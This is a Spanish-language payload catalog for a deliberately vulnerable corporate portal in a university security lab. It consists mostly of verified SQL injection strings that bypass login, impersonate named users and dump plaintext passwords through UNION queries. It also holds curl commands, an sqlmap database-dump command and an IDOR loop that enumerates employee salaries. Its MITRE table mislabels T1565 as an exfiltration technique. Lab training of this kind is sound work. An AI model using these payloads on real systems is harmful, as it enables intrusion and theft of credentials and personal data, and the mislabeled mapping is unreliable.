# Payloads de Explotación — Portal Corporativo Vulnerable

Catálogo de vectores para el laboratorio de ciberseguridad (UCAB). Todos los payloads de este documento fueron **verificados** contra la aplicación en ejecución.

> ⚠️ Uso exclusivo dentro de la red aislada Host-Only del laboratorio. Las dos vulnerabilidades son intencionales (fase vulnerable).

- **VM Víctima (Blue Team):** `http://192.168.x.102:8080`
- En desarrollo local: `http://localhost:8080`

Sustituye `<HOST>` por la IP/host correspondiente en los ejemplos.

---

## Vulnerabilidad 2 — Inyección SQL (Riesgo ID 2 / CWE-89 / OWASP A05:2025)

**Endpoint:** `POST /api/auth/login`
**Cuerpo:** JSON `{ "username": "...", "password": "..." }`

La consulta se construye concatenando ambos campos directamente, sin parametrizar:

```sql
SELECT * FROM empleados WHERE username = '<user>' AND password = '<pass>'
```

La clave es que hay **dos** campos delimitados por comillas. Un payload válido debe **cerrar/comentar** correctamente, o las comillas quedan desbalanceadas y la consulta falla (HTTP 500).

### Lo que NO funciona (error típico)

| Payload (campo usuario) | Resultado | Motivo |
|---|---|---|
| `1' OR 1=1` | ❌ HTTP 500 | Comilla suelta → SQL inválido |

```sql
-- Consulta generada (rota):
SELECT * FROM empleados WHERE username = '1' OR 1=1' AND password = 'x'
--                                                ↑ comilla sin cerrar
```

### Payloads que SÍ funcionan

#### 1. Bypass de autenticación (entrar como ADMIN sin clave)

| Campo | Valor |
|-------|-------|
| usuario | `admin' OR '1'='1` |
| clave | cualquier cosa |

```sql
-- Comillas balanceadas; por precedencia AND>OR resulta verdadero para admin:
SELECT * FROM empleados WHERE username = 'admin' OR '1'='1' AND password = 'x'
```

```bash
curl -X POST http://<HOST>:8080/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\'' OR '\''1'\''='\''1","password":"x"}'
```

#### 2. Bypass usando comentario `--` (el más confiable)

| Campo | Valor |
|-------|-------|
| usuario | `admin' OR 1=1 -- ` |
| clave | cualquier cosa |

```sql
-- El "-- " comenta el resto de la linea (incluida la verificacion de clave):
SELECT * FROM empleados WHERE username = 'admin' OR 1=1 -- ' AND password = 'x'
```

> Nota: en PostgreSQL el comentario `--` requiere un **espacio** después para cerrar la línea correctamente.

#### 3. Suplantar a un usuario específico (sin saber su clave)

| Campo | Valor |
|-------|-------|
| usuario | `admin' -- ` |
| clave | cualquier cosa |

```sql
-- Inicia sesion como 'admin' directamente; la clave queda comentada:
SELECT * FROM empleados WHERE username = 'admin' -- ' AND password = 'x'
```

Cambia `admin` por `jfung` o `eros` para suplantar a esos usuarios.

#### 4. Inyección desde el campo de la contraseña

| Campo | Valor |
|-------|-------|
| usuario | `admin` |
| clave | `x' OR '1'='1` |

```sql
SELECT * FROM empleados WHERE username = 'admin' AND password = 'x' OR '1'='1'
-- = (false) OR (true) -> verdadero para todas las filas
```

### Exfiltración con UNION (descubrimiento de datos)

La tabla `empleados` tiene 6 columnas (`id, username, password, nombre_completo, rol, salario`).

**Importante:** la respuesta JSON del login solo expone los campos `id, username, nombreCompleto, rol` (no devuelve `password` ni `salario` directamente). Por eso, para exfiltrar un dato secreto hay que **mapearlo a una columna que sí se refleje** en la respuesta — la posición 4 (`nombre_completo`) es la más cómoda, porque sale como `nombreCompleto`.

Ejemplo verificado — volcar la **contraseña en texto claro** del admin a través del campo `nombreCompleto`:

| Campo | Valor |
|-------|-------|
| usuario | `zzz' UNION SELECT id, username, password, password, rol, salario FROM empleados WHERE rol='ADMIN' -- ` |
| clave | cualquier cosa |

```sql
SELECT * FROM empleados
WHERE username = 'zzz'
UNION SELECT id, username, password, password, rol, salario
      FROM empleados WHERE rol = 'ADMIN' -- ' AND password = 'x'
```

Respuesta (la clave aparece en `nombreCompleto`):

```json
{"mensaje":"Inicio de sesion exitoso","id":1,"nombreCompleto":"Admin123!","rol":"ADMIN","username":"admin"}
```

El endpoint devuelve **una fila a la vez** (la primera del resultado). Para recorrer toda la tabla, itera con `LIMIT 1 OFFSET <n>` o filtrando por `id`:

```
zzz' UNION SELECT id, username, password, password, rol, salario FROM empleados LIMIT 1 OFFSET 1 -- 
```

> Para automatizar el volcado completo de la base, apunta **sqlmap** a este endpoint:
> ```bash
> sqlmap -u "http://<HOST>:8080/api/auth/login" \
>   --method POST --data '{"username":"x","password":"y"}' \
>   --headers="Content-Type: application/json" --dump
> ```

---

## Vulnerabilidad 1 — Broken Access Control / IDOR (Riesgo ID 1 / CWE-639 + CWE-284 / OWASP A01:2025)

**Endpoint:** `GET /api/employees/view?emp_id=<N>`

El controlador devuelve el perfil financiero del `emp_id` solicitado **sin verificar** rol, sesión ni propiedad del recurso. Cualquier usuario puede leer los datos de otro cambiando el parámetro.

### Acceso directo a un registro ajeno

```bash
# Leer el salario del ADMIN (emp_id=1) desde una sesion estandar:
curl "http://<HOST>:8080/api/employees/view?emp_id=1"
```

### Enumeración de todos los empleados

```bash
for id in 1 2 3 4 5; do
  echo "emp_id=$id:"
  curl -s "http://<HOST>:8080/api/employees/view?emp_id=$id"
  echo
done
```

Resultado esperado (datos confidenciales expuestos):

```
emp_id=1 -> Gabriel Canino [ADMIN]    | salario=9500.00
emp_id=2 -> Jimmy Fung     [ESTANDAR] | salario=1800.50
emp_id=3 -> Eros Dos Ramos [ESTANDAR] | salario=2100.75
```

### Desde el navegador / Burp Suite

Tras iniciar sesión, la app redirige a `dashboard.html?emp_id=<tu_id>`. Basta con **editar el parámetro `emp_id` en la URL** (o interceptar y modificar la petición con Burp) para visualizar el perfil de cualquier otro empleado.

---

## Datos de prueba

| id | username | password | rol | salario |
|----|----------|----------|-----|---------|
| 1 | admin | `Admin123!` | ADMIN | 9500.00 |
| 2 | jfung | `password1` | ESTANDAR | 1800.50 |
| 3 | eros | `qwerty2025` | ESTANDAR | 2100.75 |

---

## Mapeo MITRE ATT&CK

| Táctica | Técnica | Vector en este lab |
|---------|---------|--------------------|
| Acceso Inicial (TA0001) | T1190 — Exploit Public-Facing Application | SQLi en `/api/auth/login` |
| Descubrimiento (TA0007) | T1087 — Account Discovery | IDOR en `/api/employees/view` |
| Exfiltración (TA0010) | T1565 — Data Manipulation | `UNION SELECT` / enumeración IDOR |
